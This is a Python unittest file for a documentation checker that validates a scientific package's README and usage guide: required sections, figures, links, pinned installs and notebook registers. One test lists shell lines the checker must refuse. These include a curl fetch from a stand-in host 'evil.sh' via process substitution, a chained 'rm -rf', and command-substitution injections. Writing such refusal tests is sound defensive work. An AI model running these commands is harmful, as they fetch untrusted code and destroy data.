"""Offline accept/refuse fixtures for the proposed documentation gates."""

import contextlib
import io
from pathlib import Path
import subprocess
import sys
import tempfile
import unittest

sys.path.insert(0, str(Path(__file__).resolve().parent / "gates"))
import documentation as docs

INSTALL = 'python -m pip install "fiberfeatures @ git+https://github.com/CellMigrationLab/fiberfeatures.git@v0.9.0"'
EXAMPLE = '<!-- usage: first-analysis -->\n```python\nimport fiberfeatures\nfiberfeatures.run_folder("RUN")\n```'
REGISTER = '[brick]\npackage = "fiberfeatures"\n\n[documentation]\nadopted = true\n'


def register(user=(), other=(), extra=""):
    """A brick register whose [documentation] table lists these notebooks."""
    return REGISTER + f"user_notebooks = {list(user)!r}\nother_notebooks = {list(other)!r}\n".replace("'", '"') + extra


def git(root, *args):
    subprocess.run(["git", "-C", str(root), "-c", "user.name=t", "-c", "user.email=t@example.org", *args],
                   check=True, capture_output=True)


def page(name: str) -> str:
    title = "Toy" if name == docs.README else "How to use Toy"
    chunks = [f"# {title}"]
    for heading in docs.REQUIRED[name]:
        body = "A real explanation."
        if name == docs.README and heading == docs.APPLICATIONS:
            body = "Measure cell morphology.\n\n![Cell segmentation and measurements](docs/images/application.svg)"
        if name == docs.README and heading == "Get started":
            body = "[Read the entry guide](docs/usage.md)."
        if name == docs.GUIDE and heading == "Installation":
            body = f"Install the released brick with pip:\n\n```bash\n{INSTALL}\n```"
        if name == docs.GUIDE and heading == "Your first analysis":
            body = f"Run the folder workflow on your data:\n\n{EXAMPLE}\n\nNo user-facing notebook is available."
        chunks.append(f"## {heading}\n\n{body}")
    return "\n\n".join(chunks) + "\n"


class DocumentationTests(unittest.TestCase):
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp.cleanup)
        self.root = Path(self.temp.name)
        self.write("pyproject.toml", '[project]\nname = "fiberfeatures"\nversion = "0.9.0"\n')
        self.write("src/fiberfeatures/__init__.py", '__all__ = ["run_folder"]\n')
        self.write("tools/gates_register.toml", register())
        git(self.root, "init", "-q")
        git(self.root, "commit", "-q", "--allow-empty", "-m", "fixture")
        git(self.root, "tag", "v0.8.0")
        git(self.root, "tag", "v0.9.0")
        for name in docs.REQUIRED:
            self.write(name, page(name))
        self.write("docs/images/application.svg", '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><circle cx="5" cy="5" r="3"/></svg>')

    def write(self, name, text):
        path = self.root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")

    def keys(self):
        return {issue.key for issue in docs.findings(self.root)}

    def test_complete_pages_pass(self):
        self.assertEqual(self.keys(), set())

    def test_optional_sections_and_subheadings_pass(self):
        text = page(docs.README).replace("## Supported inputs", "### Other notes\n\nUseful note.\n\n## Supported inputs")
        self.write(docs.README, text + "\n## Citation\n\nA citation.\n")
        self.assertEqual(self.keys(), set())

    def test_missing_guide_fails(self):
        (self.root / docs.GUIDE).unlink()
        self.assertIn("D2 docs/usage.md::<page> unreadable", self.keys())

    def test_missing_readme_fails(self):
        (self.root / docs.README).unlink()
        self.assertIn("D1 README.md::<page> unreadable", self.keys())

    def test_malformed_encoding_fails(self):
        (self.root / docs.GUIDE).write_bytes(b"\xff")
        self.assertIn("D2 docs/usage.md::<page> unreadable", self.keys())

    def test_missing_section_fails(self):
        self.write(docs.README, page(docs.README).replace("## Limitations", "### Limitations"))
        self.assertIn("D1 README.md::Limitations missing-section", self.keys())

    def test_case_is_canonical(self):
        self.write(docs.README, page(docs.README).replace("## What you get", "## What You Get"))
        self.assertIn("D1 README.md::What you get missing-section", self.keys())

    def test_duplicate_section_fails(self):
        self.write(docs.README, page(docs.README) + "\n## Limitations\n\nRepeated.\n")
        self.assertIn("D1 README.md::Limitations duplicate-section", self.keys())

    def test_wrong_order_fails(self):
        text = page(docs.GUIDE).replace("## Installation", "## TEMP").replace("## Before you start", "## Installation").replace("## TEMP", "## Before you start")
        self.write(docs.GUIDE, text)
        self.assertIn("D2 docs/usage.md::<page> section-order", self.keys())

    def test_optional_section_must_follow_essential_sections(self):
        self.write(docs.README, page(docs.README).replace("## Limitations", "## Architecture\n\nExtra.\n\n## Limitations"))
        self.assertIn("D1 README.md::Architecture extra-section", self.keys())

    def test_missing_title_fails(self):
        self.write(docs.GUIDE, page(docs.GUIDE).replace("# How to use Toy\n", ""))
        self.assertIn("D2 docs/usage.md::<page> title", self.keys())

    def test_empty_title_fails(self):
        self.write(docs.README, page(docs.README).replace("# Toy", "# ###"))
        self.assertIn("D1 README.md::<page> title", self.keys())

    def test_duplicate_title_fails(self):
        self.write(docs.README, page(docs.README) + "\n# Second title\n")
        self.assertIn("D1 README.md::<page> title", self.keys())

    def test_title_after_section_fails(self):
        self.write(docs.README, page(docs.README).replace("# Toy\n", "") + "\n# Toy\n")
        self.assertIn("D1 README.md::<page> title-order", self.keys())

    def test_empty_section_fails(self):
        self.write(docs.README, page(docs.README).replace("## Limitations\n\nA real explanation.", "## Limitations\n\n<!-- TODO -->\n\n### A subsection\n\nTBD"))
        self.assertIn("D1 README.md::Limitations empty-section", self.keys())

    def test_fenced_heading_is_not_section(self):
        for fence in ("```", "~~~", "````"):
            with self.subTest(fence=fence):
                text = page(docs.README).replace("## Limitations\n\nA real explanation.", f"{fence}markdown\n## Limitations\n\nNot a real section.\n{fence}")
                self.write(docs.README, text)
                self.assertIn("D1 README.md::Limitations missing-section", self.keys())

    def test_hidden_heading_is_not_section(self):
        for start, end in (("<!--", "-->"), ("<details>", "</details>")):
            with self.subTest(start=start):
                text = page(docs.README).replace("## Limitations\n\nA real explanation.", f"{start}\n## Limitations\n\nNot a real section.\n{end}")
                self.write(docs.README, text)
                self.assertIn("D1 README.md::Limitations missing-section", self.keys())

    def test_nested_raw_container_cannot_supply_heading(self):
        text = page(docs.README).replace("## Limitations\n\nA real explanation.", "<details>\n<details>\n</details>\n## Limitations\nHidden.\n</details>")
        self.write(docs.README, text)
        self.assertIn("D1 README.md::Limitations missing-section", self.keys())

    def test_comment_prefixed_heading_is_not_column_zero(self):
        self.write(docs.README, page(docs.README).replace("## Limitations", "<!-- note -->## Limitations"))
        self.assertIn("D1 README.md::Limitations missing-section", self.keys())

    def test_indented_or_quoted_heading_is_not_section(self):
        for prefix in ("    ", "> "):
            with self.subTest(prefix=prefix):
                self.write(docs.README, page(docs.README).replace("## Limitations", prefix + "## Limitations"))
                self.assertIn("D1 README.md::Limitations missing-section", self.keys())

    def test_unclosed_fence_fails(self):
        self.write(docs.GUIDE, page(docs.GUIDE) + "\n```python\nprint(1)\n")
        self.assertIn("D2 docs/usage.md::<page> unclosed-fence", self.keys())

    def test_unclosed_comment_fails(self):
        self.write(docs.GUIDE, page(docs.GUIDE) + "\n<!-- hidden\n")
        self.assertIn("D2 docs/usage.md::<page> unclosed-comment", self.keys())

    def test_inline_literal_comment_is_not_a_comment(self):
        self.write(docs.GUIDE, page(docs.GUIDE).replace("## Installation", "`<!--` is literal here.\n\n## Installation"))
        self.assertEqual(self.keys(), set())

    def test_required_guide_link(self):
        for bad in ("docs/other.md", "https://example.com/usage", "docs/usage.md#section"):
            with self.subTest(bad=bad):
                self.write(docs.README, page(docs.README).replace("docs/usage.md", bad))
                self.assertIn("D1 README.md::Get started guide-link", self.keys())

    def test_guide_link_is_not_an_image_or_code(self):
        for bad in ("![Read](docs/usage.md)", "`[Read](docs/usage.md)`", "<!-- [Read](docs/usage.md) -->", "```markdown\n[Read](docs/usage.md)\n```", "> [Read](docs/usage.md)"):
            with self.subTest(bad=bad):
                self.write(docs.README, page(docs.README).replace("[Read the entry guide](docs/usage.md).", bad))
                self.assertIn("D1 README.md::Get started guide-link", self.keys())

    def test_guide_link_wrong_section_fails(self):
        text = page(docs.README).replace("[Read the entry guide](docs/usage.md).", "See the documentation.")
        self.write(docs.README, text + "\n[Read the entry guide](docs/usage.md).\n")
        self.assertIn("D1 README.md::Get started guide-link", self.keys())

    def test_relative_dot_prefix_passes(self):
        self.write(docs.README, page(docs.README).replace("docs/usage.md", "./docs/usage.md"))
        self.assertEqual(self.keys(), set())

    def test_missing_application_heading_fails(self):
        self.write(docs.README, page(docs.README).replace(f"## {docs.APPLICATIONS}", "### Applications"))
        self.assertIn(f"D1 README.md::{docs.APPLICATIONS} missing-section", self.keys())

    def test_figure_missing_fails(self):
        self.write(docs.README, page(docs.README).replace("![Cell segmentation and measurements](docs/images/application.svg)", ""))
        self.assertIn(f"D1 README.md::{docs.APPLICATIONS} figure", self.keys())

    def test_figure_wrong_section_fails(self):
        figure = "![Cell segmentation and measurements](docs/images/application.svg)"
        self.write(docs.README, page(docs.README).replace(figure, "") + "\n" + figure + "\n")
        self.assertIn(f"D1 README.md::{docs.APPLICATIONS} figure", self.keys())

    def test_figure_missing_file_fails(self):
        (self.root / "docs/images/application.svg").unlink()
        self.assertIn(f"D1 README.md::{docs.APPLICATIONS} figure", self.keys())

    def test_empty_figure_file_fails(self):
        (self.root / "docs/images/application.svg").write_bytes(b"")
        self.assertIn(f"D1 README.md::{docs.APPLICATIONS} figure", self.keys())

    def test_non_local_or_wrong_type_figure_fails(self):
        for path in ("https://example.com/image.svg", "/docs/images/application.svg", "../outside.svg", "docs/usage.md", "docs/images/application.svg#fragment", "docs/images/application.svg?raw=1", "%2e%2e/outside.svg", "file:docs/images/application.svg"):
            with self.subTest(path=path):
                self.write(docs.README, page(docs.README).replace("docs/images/application.svg", path))
                self.assertIn(f"D1 README.md::{docs.APPLICATIONS} figure", self.keys())

    def test_alt_text_required(self):
        for label in ("", "   "):
            with self.subTest(label=label):
                self.write(docs.README, page(docs.README).replace("Cell segmentation and measurements", label))
                self.assertIn(f"D1 README.md::{docs.APPLICATIONS} figure", self.keys())

    def test_hidden_or_linked_figure_fails(self):
        figure = "![Cell segmentation and measurements](docs/images/application.svg)"
        for bad in (f"<!-- {figure} -->", f"```markdown\n{figure}\n```", f"`{figure}`", f"    {figure}", f"> {figure}", f"[{figure}](https://example.com)"):
            with self.subTest(bad=bad):
                self.write(docs.README, page(docs.README).replace(figure, bad))
                self.assertIn(f"D1 README.md::{docs.APPLICATIONS} figure", self.keys())

    def test_text_required_alongside_figure(self):
        self.write(docs.README, page(docs.README).replace("Measure cell morphology.\n\n", ""))
        self.assertIn(f"D1 README.md::{docs.APPLICATIONS} application-text", self.keys())

    def test_local_figure_dot_prefix_passes(self):
        self.write(docs.README, page(docs.README).replace("(docs/images/application.svg)", "(./docs/images/application.svg)"))
        self.assertEqual(self.keys(), set())

    def test_local_figure_percent_encoded_space_passes(self):
        path = self.root / "docs/images/application.svg"
        path.rename(path.with_name("application figure.svg"))
        self.write(docs.README, page(docs.README).replace("application.svg", "application%20figure.svg"))
        self.assertEqual(self.keys(), set())

    def test_cli_status(self):
        with contextlib.redirect_stdout(io.StringIO()):
            self.assertEqual(docs.main([str(self.root)]), 0)
            (self.root / docs.GUIDE).unlink()
            self.assertEqual(docs.main([str(self.root)]), 1)


    def test_release_install_extras_and_case(self):
        text = page(docs.GUIDE).replace('fiberfeatures @', 'fiberfeatures[notebook,zarr] @')
        self.write(docs.GUIDE, text)
        self.assertEqual(self.keys(), set())

    def test_unpinned_or_noncanonical_install_fails(self):
        original = 'python -m pip install "fiberfeatures @ git+https://github.com/CellMigrationLab/fiberfeatures.git@v0.9.0"'
        for bad in (original.replace('@v0.9.0', ''), original.replace('@v0.9.0', '@main'),
                    original.replace('@v0.9.0', '@' + 'a' * 40),
                    original.replace('/CellMigrationLab/', '/other/'),
                    original.replace('/fiberfeatures.git', '/MorphoObjects.git'),
                    'pip install fiberfeatures', 'python -m pip install fiberfeatures==0.9.0',
                    'python -m pip install -e .'):
            with self.subTest(bad=bad):
                self.write(docs.GUIDE, page(docs.GUIDE).replace(original, bad))
                self.assertIn('D2 docs/usage.md::Installation tagged-install', self.keys())
                self.assertIn('D2 docs/usage.md::Installation shell-example', self.keys())

    def test_other_brick_install_does_not_replace_own(self):
        self.write(docs.GUIDE, page(docs.GUIDE).replace('fiberfeatures @ git+', 'morphoobjects @ git+').replace('/fiberfeatures.git', '/MorphoObjects.git'))
        self.assertIn('D2 docs/usage.md::Installation tagged-install', self.keys())
        self.assertNotIn('D2 docs/usage.md::Installation shell-example', self.keys())

    def test_legacy_setup_py_name(self):
        self.write('pyproject.toml', '[tool.ruff]\nline-length = 120\n')
        self.write('setup.py', 'from setuptools import setup\nsetup(name="fiberfeatures", version="0.9.0")\n')
        self.assertEqual(self.keys(), set())

    def test_cli_shell_example_belongs_in_advanced(self):
        self.write(docs.README, page(docs.README) + '\n```bash\nfiberfeatures run RUN --settings settings.toml\n```\n')
        self.assertIn('D1 README.md::Documentation shell-example', self.keys())

    # Owner decision of 11 December 2026 (S3): the entry guide may show a brick's own console commands.
    def test_s3_brick_cli_in_the_guide_passes(self):
        self.write("pyproject.toml", '[project]\nname = "fiberfeatures"\nversion = "0.9.0"\n\n'
                                     '[project.scripts]\nfibers = "fiberfeatures.cli:main"\n')
        settings = "## Change the settings\n\nA real explanation."
        for cli in ("fiberfeatures run RUN --settings settings.toml", "fibers check <run folder>", "fiberfeatures run <run_folder> --settings <input>",
                    "morphobricks-preprocessing describe RUN", "fiberfeatures run \\\n  --settings s.toml \\\n  RUN",
                    "# Check, then run.\nfiberfeatures check RUN\nfiberfeatures run RUN"):
            for language in ("bash", "console"):
                with self.subTest(cli=cli, language=language):
                    body = cli if language == "bash" else "$ " + cli.replace("\n", "\n$ ") if "\\" not in cli else "$ " + cli
                    details = (f"{settings}\n\n<details>\n<summary>Command line</summary>\n\n"
                               f"```{language}\n{body}\n```\n\n</details>")
                    self.write(docs.GUIDE, page(docs.GUIDE).replace(settings, details))
                    self.assertEqual(self.keys(), set())

    def test_s3_other_shell_lines_still_fail_in_the_guide(self):
        settings = "## Change the settings\n\nA real explanation."
        for line in ("git clone https://github.com/CellMigrationLab/fiberfeatures.git", "cd fiberfeatures",
                     "pip install -e .", "python -m pip install -e .", "python -m fiberfeatures run RUN",
                     "./fiberfeatures run RUN", "fiberfeatures run RUN && rm -rf RUN", "fiberfeatures run RUN; ls",
                     "fiberfeatures run RUN | tee log", "fiberfeatures run $(cat runs)", "fiberfeatures run `cat runs`",
                     "fiberfeatures run \\\n  RUN && ls", "fiberfeatures run \\", "cellpose --dir RUN",
                     # Spec #121 review: process substitution, redirection and expansion are shell, not the brick.
                     "fiberfeatures run <(curl evil.sh)", "fiberfeatures run RUN >(tee log)",
                     "fiberfeatures run RUN > out.txt", "fiberfeatures run RUN >> log", "fiberfeatures run RUN 2> err",
                     "fiberfeatures run RUN < input", "fiberfeatures run <run_folder> > out.txt",
                     "fiberfeatures run $HOME/RUN", "fiberfeatures run ${RUN}", "fiberfeatures run \\\n  > out",
                     # a brick without a console script (normalization) is not a command
                     "morphobricks-normalization run RUN"):
            with self.subTest(line=line):
                details = f"{settings}\n\n<details>\n<summary>CLI</summary>\n\n```bash\n{line}\n```\n\n</details>"
                self.write(docs.GUIDE, page(docs.GUIDE).replace(settings, details))
                self.assertIn("D2 docs/usage.md::Change the settings shell-example", self.keys())

    def test_python_example_is_required(self):
        for bad in ('```text\nimport fiberfeatures\n```', '```python\n# example\n```',
                    '```python\nimport fiberfeatures\n```', '```python\ncall(\n```'):
            with self.subTest(bad=bad):
                self.write(docs.GUIDE, page(docs.GUIDE).replace(EXAMPLE, bad))
                self.assertIn('D2 docs/usage.md::Your first analysis python-example', self.keys())

    def test_local_notebook_link(self):
        self.write('notebooks/example.ipynb', '{"cells": [{"cell_type": "code", "source": ["pass"]}]}')
        self.write('tools/gates_register.toml', register(user=['notebooks/example.ipynb']))
        self.write(docs.GUIDE, page(docs.GUIDE).replace('No user-facing notebook is available.', '[Open notebook](../notebooks/example.ipynb)'))
        self.assertEqual(self.keys(), set())

    def test_declared_notebook_cannot_be_omitted(self):
        self.write('notebooks/example.ipynb', '{"cells": [{"cell_type": "code", "source": ["pass"]}]}')
        self.write('tools/gates_register.toml', register(user=['notebooks/example.ipynb']))
        self.assertIn('D2 docs/usage.md::Your first analysis notebook-link', self.keys())

    def test_invalid_notebook_links_fail(self):
        for link in ('[Open notebook](../notebooks/missing.ipynb)', '[Open notebook](https://example.com/abc.ipynb)',
                     '[Open notebook](../notebooks/../../outside.ipynb)', '[Open notebook](../notebooks/bad.ipynb)'):
            with self.subTest(link=link):
                self.write('notebooks/bad.ipynb', '{"cells": []}')
                self.write('tools/gates_register.toml', register(other=['notebooks/bad.ipynb']))
                self.write(docs.GUIDE, page(docs.GUIDE).replace('No user-facing notebook is available.', link))
                self.assertIn('D2 docs/usage.md::Your first analysis notebook-link', self.keys())

    def test_notebook_link_and_absence_conflict(self):
        self.write('notebooks/example.ipynb', '{"cells": [{"cell_type": "code"}]}')
        self.write('tools/gates_register.toml', register(user=['notebooks/example.ipynb']))
        self.write(docs.GUIDE, page(docs.GUIDE).replace('No user-facing notebook is available.', 'No user-facing notebook is available.\n\n[Open notebook](../notebooks/example.ipynb)'))
        self.assertIn('D2 docs/usage.md::Your first analysis notebook-link', self.keys())

    def test_invalid_register_fails(self):
        for text in ('routes = [\n', '[documentation]\nadopted = "yes"\n', REGISTER + 'user_notebooks = "x"\n',
                     REGISTER + 'baseline = true\n', 'documentation = 1\n'):
            with self.subTest(text=text):
                self.write('tools/gates_register.toml', text)
                self.assertIn('D2 tools/gates_register.toml::[documentation] register', self.keys())

    # Regression tests from the review of PR #107 (8 December 2026).
    def test_isolated_mode_runs(self):
        script = Path(__file__).resolve().parent / "gates" / "documentation.py"
        result = subprocess.run([sys.executable, "-I", str(script), str(self.root)], capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stderr)

    def test_utf8_bom_passes(self):
        path = self.root / docs.README
        path.write_bytes(b"\xef\xbb\xbf" + path.read_bytes())
        self.assertEqual(self.keys(), set())

    def test_python_example_in_list_item_passes(self):
        nested = '1. Run it:\n\n   <!-- usage: first-analysis -->\n   ```python\n   import fiberfeatures\n   fiberfeatures.run_folder("RUN")\n   ```'
        self.write(docs.GUIDE, page(docs.GUIDE).replace(EXAMPLE, nested))
        self.assertEqual(self.keys(), set())

    def test_html_block_cannot_supply_heading(self):
        for tag in ("p", "center", "blockquote"):
            with self.subTest(tag=tag):
                text = page(docs.README).replace("## Limitations\n\nA real explanation.", f"<{tag}>\n## Limitations\nRaw HTML.\n</{tag}>")
                self.write(docs.README, text)
                self.assertIn("D1 README.md::Limitations missing-section", self.keys())

    def test_html_block_ends_at_blank_line(self):
        text = page(docs.README).replace("## Limitations", '<p align="center">Intro</p>\n\n## Limitations')
        self.write(docs.README, text)
        self.assertEqual(self.keys(), set())

    def test_link_must_name_a_declared_notebook(self):
        self.write('notebooks/example.ipynb', '{"cells": [{"cell_type": "code", "source": ["pass"]}]}')
        self.write('notebooks/scratch.ipynb', '{"cells": [{"cell_type": "code", "source": ["pass"]}]}')
        self.write('tools/gates_register.toml', register(user=['notebooks/example.ipynb'], other=['notebooks/scratch.ipynb']))
        self.write(docs.GUIDE, page(docs.GUIDE).replace('No user-facing notebook is available.', '[Open notebook](../notebooks/scratch.ipynb)'))
        self.assertIn('D2 docs/usage.md::Your first analysis notebook-link', self.keys())

    def test_setup_py_without_pyproject(self):
        (self.root / 'pyproject.toml').unlink()
        self.write('setup.py', 'from setuptools import setup\nsetup(name="fiberfeatures", version="0.9.0")\n')
        self.assertEqual(self.keys(), set())

    def test_install_outside_installation_does_not_count(self):
        text = page(docs.GUIDE)
        install = text[text.index("```bash"):text.index("```\n", text.index("```bash") + 3) + 3]
        text = text.replace(install, "See below.").replace("## Before you start\n\nA real explanation.", "## Before you start\n\n" + install)
        self.write(docs.GUIDE, text)
        self.assertIn('D2 docs/usage.md::Installation tagged-install', self.keys())

    # ADR 0016 S1-S7, S9, S10 (owner decision of 8 December 2026).
    def test_s1_install_tag_must_equal_version_and_exist(self):
        for bad in (INSTALL.replace("@v0.9.0", "@v9.9.9"), INSTALL.replace("@v0.9.0", "@v0.8.0")):
            with self.subTest(bad=bad):
                self.write(docs.GUIDE, page(docs.GUIDE).replace(INSTALL, bad))
                self.assertIn("D2 docs/usage.md::Installation install-tag", self.keys())

    def test_s1_untagged_version_needs_upcoming_marker(self):
        self.write("pyproject.toml", '[project]\nname = "fiberfeatures"\nversion = "0.10.0"\n')
        text = page(docs.GUIDE).replace("@v0.9.0", "@v0.10.0")
        self.write(docs.GUIDE, text)
        self.assertIn("D2 docs/usage.md::Installation install-tag", self.keys())
        marked = text.replace("Install the released brick with pip:", "Upcoming release: v0.10.0 is not tagged yet.\n\nInstall the brick with pip:")
        self.write(docs.GUIDE, marked)
        self.assertEqual(self.keys(), set())
        for bad in ("Upcoming release: v0.11.0 is not tagged yet.", "upcoming release: v0.10.0 is not tagged yet.",
                    "<!-- Upcoming release: v0.10.0 is not tagged yet. -->"):
            with self.subTest(bad=bad):
                self.write(docs.GUIDE, marked.replace("Upcoming release: v0.10.0 is not tagged yet.", bad))
                self.assertIn("D2 docs/usage.md::Installation install-tag", self.keys())

    def test_s1_marker_refused_when_tag_exists_or_version_is_old(self):
        marker = "Upcoming release: v0.9.0 is not tagged yet.\n\n"
        self.write(docs.GUIDE, page(docs.GUIDE).replace("Install the released", marker + "Install the released"))
        self.assertIn("D2 docs/usage.md::Installation install-tag", self.keys())
        git(self.root, "tag", "-d", "v0.9.0")
        git(self.root, "tag", "v1.0.0")
        self.assertIn("D2 docs/usage.md::Installation install-tag", self.keys())

    def test_s1_tags_must_be_readable(self):
        git(self.root, "tag", "-d", "v0.8.0", "v0.9.0")
        self.assertIn("D2 docs/usage.md::Installation install-tag", self.keys())
        import shutil
        shutil.rmtree(self.root / ".git")
        self.assertIn("D2 docs/usage.md::Installation install-tag", self.keys())

    def test_s2_public_call_forms_pass(self):
        for code in ("from fiberfeatures import run_folder\nrun_folder('RUN')",
                     "import fiberfeatures as ff\nresult = ff.run_folder('RUN')\nprint(result)"):
            with self.subTest(code=code):
                example = f"<!-- usage: first-analysis -->\n```python\n{code}\n```"
                self.write(docs.GUIDE, page(docs.GUIDE).replace(EXAMPLE, example))
                self.assertEqual(self.keys(), set())

    def test_s2_example_must_call_the_brick(self):
        for code in ('print("hello")', "import fiberfeatures\nfiberfeatures._private('RUN')",
                     "import subprocess\nimport fiberfeatures\nsubprocess.run(['fiberfeatures', 'run'])\nfiberfeatures.run_folder('R')",
                     "import os\nimport fiberfeatures\nos.system('fiberfeatures run')\nfiberfeatures.run_folder('R')",
                     "from fiberfeatures.cli import main\nmain()", "import numpy\nnumpy.zeros(3)"):
            with self.subTest(code=code):
                example = f"<!-- usage: first-analysis -->\n```python\n{code}\n```"
                self.write(docs.GUIDE, page(docs.GUIDE).replace(EXAMPLE, example))
                self.assertIn("D2 docs/usage.md::Your first analysis python-example", self.keys())

    def test_s2_marker_and_all_required(self):
        self.write(docs.GUIDE, page(docs.GUIDE).replace("<!-- usage: first-analysis -->\n", ""))
        self.assertIn("D2 docs/usage.md::Your first analysis python-example", self.keys())
        self.write(docs.GUIDE, page(docs.GUIDE))
        self.write("src/fiberfeatures/__init__.py", "from .api import run_folder\n")
        self.assertIn("D2 docs/usage.md::Your first analysis python-example", self.keys())

    def test_s3_every_fence_is_labelled(self):
        for file in docs.REQUIRED:
            with self.subTest(file=file):
                self.write(file, page(file) + "\n## Notes\n\nThe command below runs the brick.\n\n```\nfiberfeatures run RUN\n```\n")
                self.assertIn(f"{docs.GATES[file]} {file}::Notes unlabelled-fence", self.keys())
                self.write(file, page(file) + "\n## Notes\n\nThe output looks like this.\n\n```text\nOK\n```\n")
                self.assertEqual(self.keys(), set())
                self.write(file, page(file))

    def test_s4_placeholders_and_marks_are_empty(self):
        for body in ("TODO: write this section.", ".", "<br>", "- TBD, see later notes", "Coming soon: more text here.",
                     "See below.", "```python\nprint('only code here')\n```"):
            with self.subTest(body=body):
                self.write(docs.README, page(docs.README).replace("## Limitations\n\nA real explanation.", f"## Limitations\n\n{body}"))
                self.assertIn("D1 README.md::Limitations empty-section", self.keys())

    def test_s5_local_links_and_images_resolve(self):
        self.write("docs/advanced/guide.md", "# Guide\n\n## Folder input\n\nText.\n")
        good = "## Documentation\n\nSee [the guide](docs/advanced/guide.md#folder-input) and ![A real cell](docs/images/application.svg)."
        base = page(docs.README).replace("## Documentation\n\nA real explanation.", good)
        self.write(docs.README, base)
        self.assertEqual(self.keys(), set())
        for bad in ("docs/advanced/missing.md", "docs/advanced/guide.md#no-such-anchor", "../outside.md"):
            with self.subTest(bad=bad):
                self.write(docs.README, base.replace("docs/advanced/guide.md#folder-input", bad))
                self.assertIn("D1 README.md::Documentation broken-link", self.keys())
        self.write(docs.README, base.replace("](docs/images/application.svg).", "](docs/images/missing.png)."))
        self.assertIn("D1 README.md::Documentation broken-link", self.keys())
        self.write(docs.README, page(docs.README))
        self.write(docs.GUIDE, page(docs.GUIDE).replace("## Change the settings\n\nA real explanation.", "## Change the settings\n\nSee [the settings](advanced/settings.md) for details."))
        self.assertIn("D2 docs/usage.md::Change the settings broken-link", self.keys())

    def test_s6_register_is_required(self):
        (self.root / "tools/gates_register.toml").unlink()
        self.assertIn("D2 docs/usage.md::Your first analysis notebook-register", self.keys())
        self.write("tools/gates_register.toml", REGISTER)
        self.assertIn("D2 docs/usage.md::Your first analysis notebook-register", self.keys())

    def test_s6_unclassified_notebook_blocks_absence_statement(self):
        self.write("notebooks/Workflow.ipynb", '{"cells": [{"cell_type": "code", "source": ["pass"]}]}')
        self.assertIn("D2 docs/usage.md::Your first analysis notebook-register", self.keys())
        self.write("tools/gates_register.toml", register(other=["notebooks/Workflow.ipynb"]))
        self.assertEqual(self.keys(), set())
        self.write("tools/gates_register.toml", register(user=["notebooks/Workflow.ipynb"]))
        self.assertIn("D2 docs/usage.md::Your first analysis notebook-link", self.keys())

    def test_s6_only_user_notebooks_are_linked(self):
        self.write("notebooks/verify.ipynb", '{"cells": [{"cell_type": "code", "source": ["pass"]}]}')
        self.write("tools/gates_register.toml", register(other=["notebooks/verify.ipynb"]))
        self.write(docs.GUIDE, page(docs.GUIDE).replace("No user-facing notebook is available.", "[Open notebook](../notebooks/verify.ipynb)"))
        self.assertIn("D2 docs/usage.md::Your first analysis notebook-link", self.keys())
        self.write("tools/gates_register.toml", register(user=["notebooks/verify.ipynb"], other=["notebooks/verify.ipynb"]))
        self.assertIn("D2 docs/usage.md::Your first analysis notebook-register", self.keys())
        self.write("tools/gates_register.toml", register(other=["notebooks/gone.ipynb"]))
        self.assertIn("D2 docs/usage.md::Your first analysis notebook-register", self.keys())

    def test_s6_each_notebook_is_classified_exactly_once_as_a_notebook(self):
        # ChatGPT review cc B3: a duplicate in one list, an alias of a path or a non-notebook passed
        self.write("notebooks/verify.ipynb", '{"cells": [{"cell_type": "code", "source": ["pass"]}]}')
        bad = "D2 docs/usage.md::Your first analysis notebook-register"
        for user, other in ((["notebooks/verify.ipynb", "notebooks/verify.ipynb"], []),
                            ([], ["notebooks/verify.ipynb", "notebooks/verify.ipynb"]),
                            (["notebooks/verify.ipynb"], ["./notebooks/verify.ipynb"]),
                            ([], ["notebooks/verify.ipynb", "README.md"]),
                            ([], ["notebooks/verify.ipynb", "pyproject.toml"])):
            with self.subTest(user=user, other=other):
                self.write("tools/gates_register.toml", register(user=user, other=other))
                self.assertIn(bad, self.keys())
        for other in (["notebooks/verify.ipynb"], ["./notebooks/verify.ipynb"]):
            with self.subTest(other=other):
                self.write("tools/gates_register.toml", register(other=other))
                self.assertEqual(self.keys(), set())

    def test_s9_an_external_page_is_not_a_protected_anchor(self):
        self.write("docs/README.md", "# Docs\n\n## Analysis guides\n\nList.\n")
        for bad in ("https://example.invalid/deleted.md#gone", "//example.invalid/docs/README.md#analysis-guides"):
            with self.subTest(bad=bad):
                self.write("tools/gates_register.toml", register(extra=f'protected_anchors = ["{bad}"]\n'))
                self.assertIn("D2 tools/gates_register.toml::[documentation] protected-anchor", self.keys())

    def test_s7_pytorch_cpu_index_only(self):
        cpu = INSTALL.replace("install ", "install --extra-index-url https://download.pytorch.org/whl/cpu ")
        self.write(docs.GUIDE, page(docs.GUIDE).replace(INSTALL, cpu))
        self.assertEqual(self.keys(), set())
        for bad in (cpu.replace("/whl/cpu", "/whl/cu121"), cpu.replace("download.pytorch.org", "example.org"),
                    INSTALL + " --extra-index-url https://download.pytorch.org/whl/cpu",
                    cpu.replace("/whl/cpu ", "/whl/cpu \\\n    "),
                    INSTALL.replace("install ", "install --index-url https://download.pytorch.org/whl/cpu ")):
            with self.subTest(bad=bad):
                self.write(docs.GUIDE, page(docs.GUIDE).replace(INSTALL, bad))
                self.assertIn("D2 docs/usage.md::Installation shell-example", self.keys())

    def test_s9_advanced_index_is_linked_when_present(self):
        self.write("docs/advanced/README.md", "# Advanced\n\nIndex.\n")
        self.assertIn("D1 README.md::Documentation advanced-index", self.keys())
        for link in ("docs/advanced/README.md", "./docs/advanced/README.md", "docs/advanced/"):
            with self.subTest(link=link):
                self.write(docs.README, page(docs.README).replace("## Documentation\n\nA real explanation.", f"## Documentation\n\nRead [the advanced documentation]({link}) next."))
                self.assertEqual(self.keys(), set())

    def test_s9_protected_anchors_resolve(self):
        self.write("docs/README.md", "# Docs\n\n## Analysis guides\n\nList.\n")
        self.write("tools/gates_register.toml", register(extra='protected_anchors = ["docs/README.md#analysis-guides"]\n'))
        self.assertEqual(self.keys(), set())
        for bad in ("docs/README.md#index", "docs/README.md", "docs/gone.md#analysis-guides"):
            with self.subTest(bad=bad):
                self.write("tools/gates_register.toml", register(extra=f'protected_anchors = ["{bad}"]\n'))
                self.assertIn("D2 tools/gates_register.toml::[documentation] protected-anchor", self.keys())

    def test_s10_inactive_until_the_register_opts_in(self):
        self.write(docs.README, "# Old README\n")
